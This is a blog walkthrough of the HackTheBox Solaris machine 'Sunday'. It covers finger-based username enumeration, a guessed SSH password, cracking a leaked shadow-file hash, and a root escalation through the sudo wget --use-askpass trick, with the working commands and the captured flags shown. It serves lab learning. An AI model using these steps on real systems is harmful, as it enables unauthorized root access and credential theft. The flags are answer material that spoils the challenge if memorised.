---
title: "Hackthebox Sunday Walkthrough"
description: "Hackthebox Sunday Walkthrough"
date: 2026-12-19 18:27:50 +0530
categories: [Walkthrough]
tags: [hackthebox,Sunday,Walkthrough,Solaris]
image :
    path : /assets/img/sunday/banner.png
---

- Sunday is an Easy Level Machine running Oracle Solaris . we enumerate usernames through the old `finger` service , crack a password out of a leaked shadow backup , and then escalate to root through a `sudo` `wget` misconfiguration .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan . this box is a little slow to scan so i use `--max-retries 0 -Pn` to get through it .

```
â”Œâ”€â”€(kaliã‰¿kali)-[~/HTB/sunday]
â””â”€$ nmap -p- 10.10.10.76 --max-retries 0 -Pn
PORT      STATE SERVICE
79/tcp    open  finger
111/tcp   open  rpcbind
6787/tcp  open  smc-admin
22022/tcp open  unknown   (ssh)
```

![](/assets/img/sunday/20250621080155.png)

![](/assets/img/sunday/20250621080216.png)

- the interesting one here is `finger` on port `79` . finger is an old protocol that lets you query who is logged in / which users exist on a system , and it is perfect for username enumeration . ssh is on the non standard port `22022` .

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i use pentestmonkey's `finger-user-enum` script with a wordlist to brute force valid usernames through the finger service .

![](/assets/img/sunday/20250621110150.png)

![](/assets/img/sunday/20250621105715.png)

![](/assets/img/sunday/20250621110137.png)

![](/assets/img/sunday/20250621110215.png)

- this reveals a couple of valid users , `sammy` and `sunny` . the box name is Sunday , and weak themed passwords are common , so i try `sunny:sunday` over SSH and it works .

![](/assets/img/sunday/20250621110748.png)

![](/assets/img/sunday/20250621110910.png)

- as `sunny` i look around and find a backup of the shadow file sitting in `/backup/shadow.backup` which i can read . it contains the password hash for `sammy` .

![](/assets/img/sunday/20250621111438.png)

![](/assets/img/sunday/20250621111429.png)

![](/assets/img/sunday/20250621111728.png)

- i save sammy's hash and crack it with john , which gives me sammy's password .

![](/assets/img/sunday/20250621111744.png)

![](/assets/img/sunday/20250621111935.png)

![](/assets/img/sunday/20250621112115.png)

![](/assets/img/sunday/20250621112128.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- i SSH in as `sammy` and check `sudo -l` , which shows i can run `/usr/bin/wget` as root without a password .

```
-bash-5.1$ sudo -l 
User sammy may run the following commands on sunday:
    (root) NOPASSWD: /usr/bin/wget
```

- `sudo wget` as root is a known escalation . the trick from GTFObins is the `--use-askpass` option , which makes wget execute a program of our choice . i point it at a tiny script that spawns a shell , and since wget runs as root , the shell is root .

```
-bash-5.1$ TF=$(mktemp)
-bash-5.1$ chmod +x $TF
-bash-5.1$ echo -e '#!/bin/sh\n/bin/sh 1>&0' >$TF
-bash-5.1$ sudo wget --use-askpass=$TF 0
root@sunday:/home/sammy# whoami
root
```

- and we are root . both flags are then easy to grab

```
root@sunday:/home/sammy# cat /root/root.txt
b55caf5f9cd98f128784eef1cb49ac9b
root@sunday:/home/sammy# cat /home/sammy/user.txt
4d8f1fce5c08101f3f56ce02d0de94a8
```

- Sunday is a nice change of pace since it is Solaris , and it teaches finger enumeration plus the handy `sudo wget` GTFObins trick .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
